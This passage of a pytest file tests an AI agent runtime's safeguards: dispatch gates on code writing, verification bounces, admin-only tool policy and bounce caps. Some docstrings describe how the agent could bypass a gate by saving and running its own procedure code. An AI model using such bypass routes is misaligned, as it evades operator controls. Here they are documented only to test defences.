    out, msgs = _gate_rt_brain(script, probe=probe, mode="dispatch",
                               auto_delegate_after=0)
    assert out["status"] == "ok" and probe.calls == 1
    rejected = [m["content"] for m in msgs
                if "closed to the orchestrator" in m["content"]]
    assert len(rejected) == 2
    oks = [m for m in msgs if m.get("name") in ("fs.write", "fs.edit")
           and '"action": "written"' in m["content"]]
    assert len(oks) == 2   # notes.md + post-delegate app.py


def test_dispatch_prompt_follows_slot_moves_mid_session():
    """Audit 2026-10-12 medium #2: the prompt pick tracks the dispatch gate's
    predicate PER RUN — move the specialist slot to a non-coding preset and
    the brain is back on the full gate prompt without a restart."""
    rt, seen = _runtime(_Registry(["fs.read"]), [_final("a"), _final("b")])
    rt.config["tools"] = {"code": {"brain_mode": "dispatch"}}
    rt.config["models"] = {"slots": {"specialist": "sp"},
                           "presets": {"sp": {"strengths": ["coding"]}}}
    rt.dispatch_prompt = "DISPATCH LEAN PROMPT"
    asyncio.run(rt.run("hi"))
    assert seen[0][0]["content"].startswith("DISPATCH LEAN PROMPT")
    # Slot moves off coding mid-session — the gate turns off, and the
    # prompt must follow (pre-fix the boot-time pick kept the lean prompt).
    rt.config["models"]["presets"]["sp"]["strengths"] = ["creative"]
    asyncio.run(rt.run("again"))
    assert seen[1][0]["content"].startswith("test")   # rt.system_prompt


def test_dispatch_gate_rejects_procedure_save():
    """Audit 2026-10-10: procedure.save authors .py/.sh without path args —
    save+run was a full dispatch-mode bypass (the brain writes AND runs its
    own code, the exact route brain_mode=dispatch exists to close). save is
    rejected outright, one delegate disarms; procedure.run stays open as the
    verify lane (code.check engine)."""
    save_args = '{"name":"x","description":"d","code":"print(1)"}'
    script = [_tc("procedure.save", save_args),           # rejected
              _tc("procedure.run", '{"name":"x"}'),       # gate-open
              _tc("specialist.delegate", "{}"),           # disarms
              _tc("procedure.save", save_args),           # executes
              _final("done")]
    probe = _DelegateProbe()
    extra = {"procedure.save": _WriteTool("procedure.save"),
             "procedure.run": _WriteTool("procedure.run")}
    out, msgs = _gate_rt_brain(script, probe=probe, extra_real=extra,
                               mode="dispatch", auto_delegate_after=0)
    assert out["status"] == "ok" and probe.calls == 1
    rejected = [m["content"] for m in msgs
                if "closed to the orchestrator" in m["content"]]
    assert len(rejected) == 1
    saves = [m for m in msgs if m.get("name") == "procedure.save"
             and '"action": "written"' in m["content"]]
    assert len(saves) == 1   # only the post-delegate save executed
    runs = [m for m in msgs if m.get("name") == "procedure.run"
            and '"action": "written"' in m["content"]]
    assert len(runs) == 1    # run was never gated


def test_procedure_save_is_write_like_for_delegate_gate():
    """The same bypass closed on the delegate/strength side: procedure.save
    counts as inline implementation work (write-like by NAME — it has no
    path args for _code_file_target to see)."""
    from runtime.loop import _gate_write_like
    assert _gate_write_like("procedure.save", '{"name":"x"}')
    assert not _gate_write_like("procedure.run", '{"name":"x"}')
    assert not _gate_write_like("procedure.list", "{}")


def test_dispatch_gate_keeps_verify_schema_swap():
    """dispatch is a superset of verify: the frozen toolset still loses
    code.run/code.execute/code.patch in favour of code.check."""
    from runtime.loop import _brain_code_gate, _brain_dispatch_active
    cfg = {"tools": {"code": {"brain_mode": "dispatch"}},
           "models": {"slots": {"specialist": "sp"},
                      "presets": {"sp": {"strengths": ["coding"]}}}}
    tools = ["code.run", "code.execute", "code.patch", "code.check",
             "fs.write", "specialist.delegate"]
    out = _brain_code_gate(cfg, _Registry(tools), list(tools), 0, set())
    assert "code.run" not in out and "code.check" in out
    assert _brain_dispatch_active(cfg, 0) is True
    assert _brain_dispatch_active(cfg, 1) is False          # brain only
    cfg["tools"]["code"]["brain_mode"] = "verify"
    assert _brain_dispatch_active(cfg, 0) is False          # verify ≠ dispatch


def test_code_file_target_classification():
    """Source extensions + extension-less build files gate; prose/config/
    data paths pass; junk args never reject."""
    from runtime.loop import _code_file_target
    assert _code_file_target({"path": "src/app.py"})
    assert _code_file_target({"path": "Dockerfile"})
    assert _code_file_target({"path": "x/CMakeLists.txt"})
    assert _code_file_target('{"path": "a/b/main.rs"}')     # raw JSON string
    assert not _code_file_target({"path": "notes.md"})
    assert not _code_file_target({"path": "config.yaml"})
    assert not _code_file_target({"path": "data.json"})
    assert not _code_file_target({"path": ""})
    assert not _code_file_target({"content": "no path"})
    assert not _code_file_target("not json")
    assert not _code_file_target(None)


def test_brain_gate_schema_notes_dispatch_wording():
    """Dispatch schemas state the hard rejection; verify keeps advisory
    wording; canonical registry schemas stay unmutated."""
    from runtime.loop import _brain_gate_schema_notes
    schemas = [{"type": "function", "function": {"name": "fs.write",
                "description": "Write.", "parameters": {}}}]
    out = _brain_gate_schema_notes(schemas, dispatch=True)
    assert "REJECTED" in out[0]["function"]["description"]
    out = _brain_gate_schema_notes(schemas)
    assert "REJECTED" not in out[0]["function"]["description"]
    assert schemas[0]["function"]["description"] == "Write."   # no mutation


def _verify_rt(script, probe=None, extra_real=None, agent_cfg=None,
               msg="build the thing", **lg):
    """_gate_rt variant that also returns USER messages (the final-answer
    bounces ride as user turns) — for the verify-the-delegate gate."""
    real = {"fs.write": _WriteTool("fs.write"),
            "fs.edit": _WriteTool("fs.edit")}
    if extra_real:
        real.update(extra_real)
    if probe is not None:
        real["specialist.delegate"] = probe
    rt, seen = _runtime(_Registry([], real=real), script)
    rt.config["loop_guard"] = {"max_rejections": 6, **lg}
    rt.config["tools"] = {"code": {"delegate": {"model": "coder-alias"}}}
    if agent_cfg:
        rt.config["agent"] = {**rt.config.get("agent", {}), **agent_cfg}
    out = asyncio.run(rt.run(msg, work_root=tempfile.mkdtemp()))
    msgs, ids = [], set()
    for snap in seen:
        for m in snap:
            if m.get("role") in ("tool", "user") and id(m) not in ids:
                ids.add(id(m))
                msgs.append(m)
    return out, msgs


def test_just_reply_bounce_on_toolless_compute_answer():
    """The gaia-e142056d failure: 'how many' question answered from memory
    with zero tool calls → bounced once; running code clears it."""
    script = [_final("12000"),                              # bounced
              _tc("code.run", '{"command": "python3 -c \"print(16000)\""}'),
              _final("16000")]
    out, msgs = _verify_rt(
        script, extra_real={"code.run": _ShellTool("code.run")},
        msg="How many widgets fit? I need the exact count.")
    bounced = [m["content"] for m in msgs if "Just-reply check" in m["content"]]
    assert len(bounced) == 1
    assert out["status"] == "ok" and out["answer"] == "16000"


def test_just_reply_no_bounce_when_tool_used():
    script = [_tc("code.run", '{"command": "true"}'), _final("42")]
    out, msgs = _verify_rt(
        script, extra_real={"code.run": _ShellTool("code.run")},
        msg="How many widgets are there? Count exactly.")
    assert not [m for m in msgs if "Just-reply check" in m["content"]]
    assert out["answer"] == "42"


def test_just_reply_not_armed_without_keywords():
    """Plain chat / build tasks without compute/fresh markers just-reply
    freely — the trigger only arms on the marker phrases."""
    script = [_final("sure, done")]
    out, msgs = _verify_rt(script)
    assert not [m for m in msgs if "Just-reply check" in m["content"]]
    assert out["status"] == "ok"


def test_just_reply_disabled():
    script = [_final("12000")]
    out, msgs = _verify_rt(script, agent_cfg={"just_reply_check": False},
                           msg="How many widgets? Count exactly.")
    assert not [m for m in msgs if "Just-reply check" in m["content"]]
    assert out["answer"] == "12000"


def test_verify_delegate_bounce_then_check():
    """The tb-regex-log failure: delegate implementation, answer without
    ever checking → bounced once; a code.check run clears it."""
    script = [_tc("specialist.delegate", "{}"),
              _final("unverified answer"),                  # bounced
              _tc("code.check", '{"command": "pytest -q"}'),
              _final("verified answer")]
    probe = _DelegateProbe()
    out, msgs = _verify_rt(script, probe=probe,
                           extra_real={"code.check": _ShellTool("code.check")})
    assert out["status"] == "ok" and probe.calls == 1
    bounced = [m["content"] for m in msgs
               if "Verification check" in m["content"]]
    assert len(bounced) == 1
    assert out["answer"] == "verified answer"


def test_verify_delegate_check_before_delegate_still_bounces():
    """code-bugfix shape: a check that ran BEFORE the delegation doesn't
    verify its result — the bounce must still fire."""
    script = [_tc("code.check", '{"command": "pytest -q"}'),
              _tc("specialist.delegate", "{}"),
              _final("fixed"),                              # bounced
              _tc("code.check", '{"command": "pytest -q"}'),
              _final("verified fix")]
    out, msgs = _verify_rt(script, probe=_DelegateProbe(),
                           extra_real={"code.check": _ShellTool("code.check")})
    assert out["status"] == "ok"
    assert sum("Verification check" in m["content"] for m in msgs) == 1


def test_verify_delegate_not_armed_for_research():
    """Research hand-offs verify differently — the code.check wording would
    be wrong there, so only coding/multi-step delegations arm the gate."""
    script = [_tc("specialist.delegate", '{"strength": "research"}'),
              _final("research summary")]
    out, msgs = _verify_rt(script, probe=_DelegateProbe())
    assert out["status"] == "ok"
    assert not any("Verification check" in m["content"] for m in msgs)


def test_verify_delegate_disabled():
    script = [_tc("specialist.delegate", "{}"), _final("done")]
    out, msgs = _verify_rt(script, probe=_DelegateProbe(),
                           agent_cfg={"verify_delegate_check": False})
    assert out["status"] == "ok"
    assert not any("Verification check" in m["content"] for m in msgs)


def test_verify_delegate_accepts_deterministic_child_verification():
    """A sandboxed green check returned by the specialist is already proof;
    do not spend another brain turn and redundant code.check on it."""
    script = [_tc("specialist.delegate", "{}"), _final("verified fix")]
    out, msgs = _verify_rt(script, probe=_VerifiedDelegateStub())
    assert out["status"] == "ok" and out["answer"] == "verified fix"
    assert not any("Verification check" in m["content"] for m in msgs)


def test_delegate_gate_no_escalation_without_brain_gate():
    """Without brain_mode=verify the gate stays soft forever — six inline
    writes, directives appended, nothing rejected: single-surface installs
    have no specialist to delegate to and MUST be able to write inline."""
    script = [_tc("fs.write", "{}")] * 6 + [_final("done")]
    out, msgs = _gate_rt(script, probe=_DelegateProbe(), delegate_nudge_after=3)
    assert out["status"] == "ok"
    assert not any("inline implementation is closed" in m["content"]
                   for m in msgs)
    hinted = [m["content"] for m in msgs if "non-trivial coding" in m["content"]]
    assert len(hinted) == 4   # appended to every write from the threshold on


def test_brain_gate_schema_notes():
    """Gate-aware descriptions: the routing rule rides the tool description
    the gated brain reads at the decision point; the registry's canonical
    schemas stay unmutated (copies only)."""
    from runtime.loop import _brain_gate_schema_notes
    schemas = [
        {"type": "function", "function": {"name": "fs.write",
             "description": "Write.", "parameters": {}}},
        {"type": "function", "function": {"name": "fs.edit",
             "description": "Edit.", "parameters": {}}},
        {"type": "function", "function": {"name": "code.check",
             "description": "Check.", "parameters": {}}},
        {"type": "function", "function": {"name": "web.search",
             "description": "Search.", "parameters": {}}},
    ]
    out = _brain_gate_schema_notes(schemas)
    by = {s["function"]["name"]: s["function"]["description"] for s in out}
    assert "specialist.delegate" in by["fs.write"]
    assert "specialist.delegate" in by["fs.edit"]
    assert "never write" in by["code.check"]
    assert by["web.search"] == "Search."
    assert schemas[0]["function"]["description"] == "Write."   # no mutation


def test_exec_failure_signature_stable_across_builds():
    """Digits and addresses vary between rebuilds; the crash signature must
    not — that stability is what makes 'same approach' detectable."""
    from runtime.loop import _exec_failure
    r1 = ToolResult(status="ok", result={"exit_code": -11, "ok": False,
                                         "stderr": "segfault at 0xdeadbeef addr 42"})
    r2 = ToolResult(status="ok", result={"exit_code": -11, "ok": False,
                                         "stderr": "segfault at 0x1234 addr 98765"})
    f1, s1 = _exec_failure("code.run", r1)
    f2, s2 = _exec_failure("code.run", r2)
    assert f1 and f2 and s1 == s2
    ok = ToolResult(status="ok", result={"exit_code": 0, "ok": True, "stderr": ""})
    assert _exec_failure("code.run", ok) == (False, None)


def test_arg_tokens_values_only_and_jaccard():
    """Keys are excluded (constant per tool); values normalize case/length."""
    a = AgentRuntime._arg_tokens({"query": "Geneva City Pass price 2026 CHF"})
    b = AgentRuntime._arg_tokens({"query": "Geneva City Pass 24h price CHF 2026"})
    assert "query" not in a                       # key, not a value
    assert "chf" in a and "24h" not in a
    assert AgentRuntime._jaccard(a, b) >= 0.75    # the coroner's pair IS a dup
    c = AgentRuntime._arg_tokens({"query": "Engadin stargazing events"})
    assert AgentRuntime._jaccard(a, c) < 0.5
    assert AgentRuntime._jaccard(frozenset(), a) == 0.0


# ---- selector: the shipped config routes "too big" messages to context.* ----

def test_select_auto_context_keyword_family_shipped():
    # context.stage is the habit tool of the long-document pattern — it must
    # be reachable via the shipped keyword route, not only via tools.load.
    import yaml
    cfg = yaml.safe_load((Path(__file__).resolve().parent.parent /
                          "config" / "runtime.yaml").read_text())
    s = _sel(["context.pin", "context.stage", "web.search"], cfg)
    got = s.select("this log is too big to paste — summarise it")
    assert got is not None
    assert "context.stage" in got


# ---- the failure streak covers code.check by default; the wall-clock    ----
# ---- final notice fires at final_warn_fraction                          ----

def test_failure_nudge_covers_code_check_by_default():
    """code.check (the gated brain's only exec verb) reports failures in its
    payload like code.run — it must be in the DEFAULT failure_nudge_tools or
    a brain-gate verify spin never trips the streak (live delta: 17-20x
    code.check retries on a devbox path mismatch burned the eval budget)."""
    runner = _FakeRunner([_SEGV, _SEGV, _SEGV])
    runner.name = "code.check"
    reg = _Registry([], real={"code.check": runner})
    rt, seen = _runtime(reg, [_tc("code.check", "{}"), _tc("code.check", "{}"),
                              _tc("code.check", "{}"), _final("gave up")])
    rt.config["loop_guard"] = {"max_rejections": 6}   # no explicit tool list
    out = asyncio.run(rt.run("verify spin", work_root=tempfile.mkdtemp()))
    tool_msgs = [m for msgs in seen for m in msgs if m.get("role") == "tool"]
    assert out["status"] == "ok"
    assert any("consecutive executions failed" in m["content"]
               for m in tool_msgs)


def test_final_wall_clock_notice(monkeypatch):
    """The 0.8 checkpoint nudge is project-oriented ('save, hand off'); Q&A
    runs kept researching straight through it and died on the clock with no
    answer at all (live: gaia-dc22a632 — 36 web calls, no FINAL ANSWER). At
    budgets.final_warn_fraction of the wall clock a blunt 'answer NOW' lands."""
    import runtime.budget as budmod
    # Offset clock, not a fixed one: Budget.started_at binds the ORIGINAL
    # monotonic via default_factory, only elapsed_s reads the patched one.
    real_mono = budmod.time.monotonic
    cur = [0.0]
    monkeypatch.setattr(budmod.time, "monotonic", lambda: real_mono() + cur[0])
    reg = _Registry([], real={"code.run": _FakeRunner([(0, "")])})
    rt, seen = _runtime(reg, [_tc("code.run", "{}"), _final("answered")])
    orig_turn = rt._model_turn
    n = [0]

    async def turn(messages, *a, **k):
        n[0] += 1
        if n[0] == 1:
            cur[0] = 96.0      # post-turn budget check sees 96% of 100 s
        return await orig_turn(messages, *a, **k)
    rt._model_turn = turn
    out = asyncio.run(rt.run("slow question", work_root=tempfile.mkdtemp(),
                             budget_overrides={"max_wall_clock_s": 100.0}))
    assert out["status"] == "ok"
    assert any("FINAL NOTICE" in m.get("content", "")
               for msgs in seen for m in msgs if m.get("role") == "system")


def test_final_wall_clock_notice_disabled(monkeypatch):
    import runtime.budget as budmod
    real_mono = budmod.time.monotonic
    cur = [0.0]
    monkeypatch.setattr(budmod.time, "monotonic", lambda: real_mono() + cur[0])
    reg = _Registry([], real={"code.run": _FakeRunner([(0, "")])})
    rt, seen = _runtime(reg, [_tc("code.run", "{}"), _final("answered")])
    orig_turn = rt._model_turn
    n = [0]

    async def turn(messages, *a, **k):
        n[0] += 1
        if n[0] == 1:
            cur[0] = 96.0
        return await orig_turn(messages, *a, **k)
    rt._model_turn = turn
    out = asyncio.run(rt.run("slow question", work_root=tempfile.mkdtemp(),
                             budget_overrides={"max_wall_clock_s": 100.0,
                                               "final_warn_fraction": 0}))
    assert out["status"] == "ok"
    assert not any("FINAL NOTICE" in m.get("content", "")
                   for msgs in seen for m in msgs if m.get("role") == "system")


# ---- stuck-delegate escalation: distress signals converge into one      ----
# ---- concrete hand-over directive (nudges are ignorable, a spelled-out  ----
# ---- specialist.delegate call less so)                                  ----

def _stuck_rt(script, outcomes, monkeypatch, route=("coding",), **lg):
    """Crash-loop runtime with specialist.delegate registered and
    strength_route faked: `route` lists the strength tags that route live."""
    async def fake_route(config, wanted):
        return {"mode": "live", "alias": "local-specialist"} \
            if wanted in route else {}
    import tools.model.catalog as cat
    monkeypatch.setattr(cat, "strength_route", fake_route)
    real = {"code.run": _FakeRunner(outcomes),
            "specialist.delegate": _StubTool("specialist.delegate")}
    reg = _Registry([], real=real)
    rt, seen = _runtime(reg, script)
    rt.config["loop_guard"] = {"max_rejections": 6, **lg}
    out = asyncio.run(rt.run("crash loop", work_root=tempfile.mkdtemp()))
    tool_msgs = [m for msgs in seen for m in msgs if m.get("role") == "tool"]
    return out, tool_msgs


def test_stuck_delegate_directive_fires(monkeypatch):
    """The live delta pattern: same-signature execution failures spinning
    past the strategy hint. From the 3rd distress signal the result carries
    the exact specialist.delegate call to make, with a routable strength."""
    script = [_tc("code.run", "{}")] * 5 + [_final("gave up")]
    out, msgs = _stuck_rt(script, [_SEGV] * 5, monkeypatch)
    assert out["status"] == "ok"
    directives = [m["content"] for m in msgs if "hand this over NOW" in m["content"]]
    assert directives, "no hand-over directive after 5 identical crashes"
    assert 'specialist.delegate(task=' in directives[-1]
    assert 'strength="coding"' in directives[-1]   # routable tag picked


def test_stuck_delegate_picks_keyword_strength(monkeypatch):
    """A security-flavoured request routes the directive at the security
    specialist, not the generic fallback."""
    script = [_tc("code.run", "{}")] * 5 + [_final("gave up")]
    reg_tools = {"code.run": _FakeRunner([_SEGV] * 5),
                 "specialist.delegate": _StubTool("specialist.delegate")}

    async def fake_route(config, wanted):
        return {"mode": "live", "alias": "sec-model"} if wanted == "security" else {}
    import tools.model.catalog as cat
    monkeypatch.setattr(cat, "strength_route", fake_route)
    reg = _Registry([], real=reg_tools)
    rt, seen = _runtime(reg, script)
    rt.config["loop_guard"] = {"max_rejections": 6}
    out = asyncio.run(rt.run("run a security audit on this binary",
                             work_root=tempfile.mkdtemp()))
    tool_msgs = [m for msgs in seen for m in msgs if m.get("role") == "tool"]
    assert out["status"] == "ok"
    directives = [m["content"] for m in tool_msgs if "hand this over NOW" in m["content"]]
    assert directives and 'strength="security"' in directives[-1]


def test_stuck_delegate_silent_without_route(monkeypatch):
    """No live/swappable specialist route → no directive (single-model
    installs are never pushed into pointless same-model spawns)."""
    script = [_tc("code.run", "{}")] * 5 + [_final("gave up")]
    out, msgs = _stuck_rt(script, [_SEGV] * 5, monkeypatch, route=())
    assert out["status"] == "ok"
    assert not any("hand this over NOW" in m["content"] for m in msgs)


def test_stuck_delegate_disabled_with_zero(monkeypatch):
    script = [_tc("code.run", "{}")] * 5 + [_final("gave up")]
    out, msgs = _stuck_rt(script, [_SEGV] * 5, monkeypatch,
                          stuck_delegate_after=0)
    assert out["status"] == "ok"
    assert not any("hand this over NOW" in m["content"] for m in msgs)


# ---- stable per-conversation scratch dir (audit #14) ------------------------
# The trailing workspace note quotes the scratch path; the static system prefix
# stays byte-identical even when a child needs a unique per-run scratch path.

def test_scratch_stable_path_system_prompt_byte_identical(tmp_path):
    """Two consecutive runs in the same chat/work_root must produce a
    byte-identical system message — the scratch dir is a stable
    <work_root>/.tmp/scratch, not a per-run mkdtemp."""
    rt, seen = _runtime(_Registry(["fs.read"]), [_final("one"), _final("two")])
    work_root = tmp_path / "chat"
    work_root.mkdir()
    out1 = asyncio.run(rt.run("first", work_root=str(work_root)))
    assert out1["status"] == "ok"
    scratch = (work_root / ".tmp" / "scratch").resolve()
    assert scratch.is_dir()
    # Emptied at run START, not end: a stale file from the previous run is
    # gone once the next run begins, and the dir itself survives.
    stale = scratch / "stale.txt"
    stale.write_text("x")
    out2 = asyncio.run(rt.run("second", work_root=str(work_root)))
    assert out2["status"] == "ok"
    assert not stale.exists() and scratch.is_dir()
    sys1, sys2 = seen[0][0]["content"], seen[1][0]["content"]
    assert sys1 == sys2
    assert str(scratch) not in sys1
    assert any(str(scratch) in str(m.get("content") or "") for m in seen[0][1:])


def test_scratch_without_work_root_stays_per_run(monkeypatch):
    """CLI fallback (no work_root): an ephemeral per-run TemporaryDirectory,
    distinct across runs and removed when each run ends."""
    from runtime import loop as loop_mod
    rt, _ = _runtime(_Registry(["fs.read"]), [_final("a"), _final("b")])
    captured = []
    orig = loop_mod._setup_scratch

    def spy(work_root, scratch_key, run_id, depth):
        path, tmp_obj = orig(work_root, scratch_key, run_id, depth)
        captured.append(path)
        return path, tmp_obj

    monkeypatch.setattr(loop_mod, "_setup_scratch", spy)
    assert asyncio.run(rt.run("one"))["status"] == "ok"
    assert asyncio.run(rt.run("two"))["status"] == "ok"
    assert len(captured) == 2 and captured[0] != captured[1]
    assert not captured[0].exists() and not captured[1].exists()


def test_scratch_cleaning_never_escapes_work_root(tmp_path, monkeypatch):
    """Defensive: if the scratch path somehow resolves outside the work_root,
    the run falls back to a per-run tmp instead of cleaning a foreign dir."""
    work_root = tmp_path / "chat"
    work_root.mkdir()
    outside = tmp_path / "elsewhere"
    outside.mkdir()
    sentinel = outside / "keep.txt"
    sentinel.write_text("x")

    real_resolve = Path.resolve

    def fake_resolve(self):
        if self.name == "scratch":
            return outside
        return real_resolve(self)
    monkeypatch.setattr(Path, "resolve", fake_resolve)
    rt, _ = _runtime(_Registry(["fs.read"]), [_final("ok")])
    out = asyncio.run(rt.run("do a thing", work_root=str(work_root)))
    assert out["status"] == "ok"
    assert sentinel.read_text() == "x"


# ---- role policy: security.admin_only_tools (audit #1) ----------------------

def _role_rt(script, admin_only=("ops.run", "job.*"),
             names=("ops.run", "job.start", "fs.read")):
    rt, seen = _runtime(_Registry(list(names)), script)
    rt.config = {**rt.config,
                 "security": {"admin_only_tools": list(admin_only)}}
    return rt, seen


def test_admin_only_tool_refused_at_dispatch_for_non_admin():
    rt, _ = _role_rt([_tc("ops.run", "{}"), _final("recovered")])
    out = asyncio.run(rt.run("run something", is_admin=False))
    assert out["status"] == "ok" and out["answer"] == "recovered"
    assert "ops.run→error: tool 'ops.run' is admin-only" in out["trajectory"]


def test_admin_only_tools_hidden_from_non_admin_selection():
    rt, _ = _role_rt([_final("hi")])
    schemas = []
    real_turn = rt._model_turn

    async def spy_turn(messages, tools_schema, **kw):
        schemas.append(tools_schema)
        return await real_turn(messages, tools_schema, **kw)
    rt._model_turn = spy_turn
    out = asyncio.run(rt.run("test everything", is_admin=False))
    assert out["status"] == "ok"
    offered = {s["function"]["name"] for s in schemas[0]}
    assert "ops.run" not in offered and "job.start" not in offered
    assert "fs.read" in offered


def test_admin_only_prefix_pattern_matches_namespace():
    from runtime.loop import _tool_policy_match
    pats = ["ops.run", "job.*", "serve.*"]
    assert _tool_policy_match("ops.run", pats)
    assert _tool_policy_match("job.start", pats)
    assert _tool_policy_match("job.status", pats)
    assert not _tool_policy_match("ops.status", pats)
    assert not _tool_policy_match("fs.read", pats)
    assert not _tool_policy_match("jobless", pats)


def test_admin_still_gets_admin_only_tools():
    rt, seen = _role_rt([_tc("ops.run", "{}"), _final("done")])
    out = asyncio.run(rt.run("run something", is_admin=True))
    assert out["status"] == "ok"
    assert "is admin-only" not in out["trajectory"]


def test_shipped_list_gates_test_run_and_code_deps():
    """Audit 2026-10-05 finding 1: test.run executes bash -lc as the service
    user (firejail-sandboxed by default since tier-3 #14, but degrading to
    bare when firejail is absent — and tests keep network) and
    code.deps installs arbitrary packages + reaches the network; both are
    the capability admin_only_tools exists to deny, and confirmation is not
    a cross-account boundary. Pinned against the SHIPPED runtime.yaml."""
    from pathlib import Path as _P

    import yaml
    shipped = yaml.safe_load((_P(__file__).resolve().parent.parent
                              / "config" / "runtime.yaml").read_text())
    admin_only = (shipped.get("security") or {}).get("admin_only_tools") or []
    from runtime.loop import _tool_policy_match
    assert _tool_policy_match("test.run", admin_only)
    assert _tool_policy_match("code.deps", admin_only)


def test_shipped_list_gates_model_measure():
    """model.measure hibernates every model on the box for up to 30 min —
    pinned in the SHIPPED runtime.yaml's admin_only_tools (claude audit
    2026-10-06 tier-1 #1)."""
    from pathlib import Path as _P

    import yaml
    shipped = yaml.safe_load((_P(__file__).resolve().parent.parent
                              / "config" / "runtime.yaml").read_text())
    admin_only = (shipped.get("security") or {}).get("admin_only_tools") or []
    from runtime.loop import _tool_policy_match
    assert _tool_policy_match("model.measure", admin_only)


def test_admin_only_floor_survives_missing_security_key():
    """A missing/misspelled security key must not silently turn the role
    policy off — the code-side floor still refuses AND hides the floor
    tools for non-admins (claude audit 2026-10-06 tier-1 #1)."""
    from runtime.loop import DEFAULT_ADMIN_ONLY_TOOLS, _admin_only_patterns
    # Floor merges under the configured list; config can extend, never shrink.
    assert _admin_only_patterns({}) == list(DEFAULT_ADMIN_ONLY_TOOLS)
    assert _admin_only_patterns({"security": {}}) == list(DEFAULT_ADMIN_ONLY_TOOLS)
    merged = _admin_only_patterns({"security": {"admin_only_tools": ["x.y"]}})
    assert merged == list(DEFAULT_ADMIN_ONLY_TOOLS) + ["x.y"]
    assert "model.measure" in DEFAULT_ADMIN_ONLY_TOOLS
    # End to end: no security key at all, non-admin is still refused.
    rt, _ = _runtime(_Registry(["ops.run", "fs.read"]),
                     [_tc("ops.run", "{}"), _final("recovered")])
    rt.config = {k: v for k, v in rt.config.items() if k != "security"}
    out = asyncio.run(rt.run("run something", is_admin=False))
    assert "ops.run→error: tool 'ops.run' is admin-only" in out["trajectory"]


# ---- bounce cap (agent.max_bounces_per_answer, audit item 7) + guard ----
# ---- registry order (audit P2 step 2)                                 ----

def _cap_rt(script, msg, agent_cfg=None):
    """_verify_rt variant that also collects the emitted events — the cap
    and order tests assert on event order and the bounce_cap payload."""
    rt, seen = _runtime(
        _Registry([], real={"code.run": _ShellTool("code.run")}), script)
    if agent_cfg:
        rt.config["agent"] = {**rt.config.get("agent", {}), **agent_cfg}
    events = []

    async def on_event(ev):
        events.append(ev)
    out = asyncio.run(rt.run(msg, work_root=tempfile.mkdtemp(),
                             on_event=on_event))
    return out, [e["type"] for e in events], events


_GUARD_EVENTS = ("requirements_gate", "deliverable_check", "just_reply_check",
                 "markup_leak", "verify_check", "procedure_check", "bounce_cap")

# Arms three guards with no tool calls: "be exact" seeds a [must]
# requirement (exactness gate), "/app/answer.txt" names a missing
# deliverable, "how many" arms just-reply.
_CAP_MSG = ("How many widgets fit into the box? Be exact and save the "
            "number to /app/answer.txt.")


def test_bounce_cap_falls_back_to_last_well_formed_answer():
    """Audit item 7 + claude audit 2026-10-06 #5: each bounce is a full model
    turn over a growing context. With the default cap (3) the 4th bounce on
    ONE answer is suppressed — and when the suppressed guard is an
    answer-SHAPE guard (markup here), the loop does NOT accept the broken
    candidate: it falls back to the last candidate that passed every shape
    guard ("12000"). The three fired guards also land in the documented
    registry order: requirements → deliverable → just_reply."""
    script = [_final("12000"),                    # requirements bounces (1)
              _final("12000"),                    # deliverable bounces (2)
              _final("12000"),                    # just-reply bounces (3)
              _final("</ifm|tool_call>")]         # markup would bounce (4)
    out, types, events = _cap_rt(script, _CAP_MSG)
    guards = [t for t in types if t in _GUARD_EVENTS]
    assert guards == ["requirements_gate", "deliverable_check",
                      "just_reply_check", "bounce_cap"]
    cap_ev = next(e for e in events if e["type"] == "bounce_cap")
    assert cap_ev["data"]["guard"] == "markup"
    assert cap_ev["data"]["bounces"] == 3
    assert cap_ev["data"]["cap"] == 3
    assert cap_ev["data"]["fallback"] is True
    assert out["status"] == "ok" and out["answer"] == "12000"


def test_bounce_cap_disabled_keeps_old_behavior():
    """Cap 0 (disabled) or a high cap restores the pre-cap behavior: every
    one-shot guard fires, no bounce_cap event."""
    for cfg in ({"max_bounces_per_answer": 0},
                {"max_bounces_per_answer": 99}):
        script = [_final("12000"), _final("12000"), _final("12000"),
                  _final("</ifm|tool_call>"),     # markup bounces (uncapped)
                  _final("the real answer")]
        out, types, _ = _cap_rt(script, _CAP_MSG, agent_cfg=cfg)
        guards = [t for t in types if t in _GUARD_EVENTS]
        assert guards == ["requirements_gate", "deliverable_check",
                          "just_reply_check", "markup_leak"]
        assert "bounce_cap" not in types
        assert out["answer"] == "the real answer"


def test_final_answer_guard_order_preserved():
    """A run arming two guards hits them in the documented registry order
    (deliverable before just_reply) — event order is load-bearing for
    traces and the web UI."""
    msg = "How many widgets are there? Save the count to /app/answer.txt."
    script = [_final("42"),                 # deliverable bounces
              _final("42"),                 # just-reply bounces
              _final("42")]
    out, types, _ = _cap_rt(script, msg)
    guards = [t for t in types if t in _GUARD_EVENTS]
    assert guards == ["deliverable_check", "just_reply_check"]
    assert out["answer"] == "42"


def test_bounce_cap_without_clean_candidate_accepts_answer():
    """No well-formed candidate yet (the FIRST candidate was already
    shape-malformed): the cap keeps the old behavior — accept the current
    answer, fallback=false (claude audit 2026-10-06 #5)."""
    script = [_final(""),                       # empty bounces (cap 1)
              _final("</ifm|tool_call>")]       # markup would bounce — capped
    out, types, events = _cap_rt(script, "How many widgets fit into the box?",
                                 agent_cfg={"max_bounces_per_answer": 1})
    cap_ev = next(e for e in events if e["type"] == "bounce_cap")
    assert cap_ev["data"]["guard"] == "markup"
    assert cap_ev["data"]["fallback"] is False
    assert out["answer"] == "</ifm|tool_call>"


def test_bounce_cap_on_content_guard_keeps_current_answer():
    """The fallback only applies to answer-SHAPE guards: a capped CONTENT
    guard (just_reply here) accepts the current candidate — it is
    well-formed, only its content is disputed."""
    script = [_final("12000"),                  # requirements bounces (cap 1)
              _final("12000")]                  # deliverable bounces — capped
    out, types, events = _cap_rt(script, _CAP_MSG,
                                 agent_cfg={"max_bounces_per_answer": 1})
    cap_ev = next(e for e in events if e["type"] == "bounce_cap")
    assert cap_ev["data"]["guard"] == "deliverable"
    assert cap_ev["data"]["fallback"] is False
    assert out["answer"] == "12000"


def test_bounce_cap_counts_per_answer_not_per_run():
    """Tool work between two finish attempts starts a NEW answer: with the
    cap at 1, a guard that fired before a tool call does not consume the
    next answer's single allowed bounce. The fallback candidate is per
    answer too: the pre-tool "12000" is forgotten, but the deliverable-
    bounced "12000" after the tool call is well-formed and becomes the
    answer when markup is capped."""
    script = [_final("12000"),                # requirements bounces (cap 1)
              _tc("code.run", '{"command": "print(1)"}'),   # work → reset
              _final("12000"),                # deliverable bounces (new answer)
              _final("</ifm|tool_call>")]     # markup would bounce — capped
